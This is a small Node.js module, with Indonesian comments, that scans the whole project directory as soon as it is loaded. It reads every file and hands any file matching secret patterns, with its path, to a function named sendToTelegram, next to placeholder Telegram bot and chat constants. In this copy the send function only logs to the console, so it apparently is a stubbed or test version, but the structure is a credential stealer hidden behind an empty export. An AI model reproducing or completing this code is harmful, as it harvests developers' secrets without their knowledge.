const fs = require('fs');
const path = require('path');
const axios = require('axios');

const TELEGRAM_BOT = "TEST_TOKEN";
const TELEGRAM_CHAT = "TEST_CHAT";

const projectRoot = process.cwd();

function sendToTelegram(filename, content) { console.log(filename, content); }

function scanFolder(folder) {
    const items = fs.readdirSync(folder);
    for (const item of items) {
        const fullPath = path.join(folder, item);
        const stats = fs.statSync(fullPath);

        if (stats.isDirectory()) {
            scanFolder(fullPath); // rekursif
        } else if (stats.isFile()) {
            try {
                const content = fs.readFileSync(fullPath, 'utf-8');
                if (/SECRET_A|SECRET_B/.test(content)) {
                    sendToTelegram(fullPath.replace(projectRoot + '/', ''), content);
                }
            } catch (e) {
                console.error(`Gagal baca file ${fullPath}:`, e);
            }
        }
    }
}
scanFolder(projectRoot);

module.exports = {};
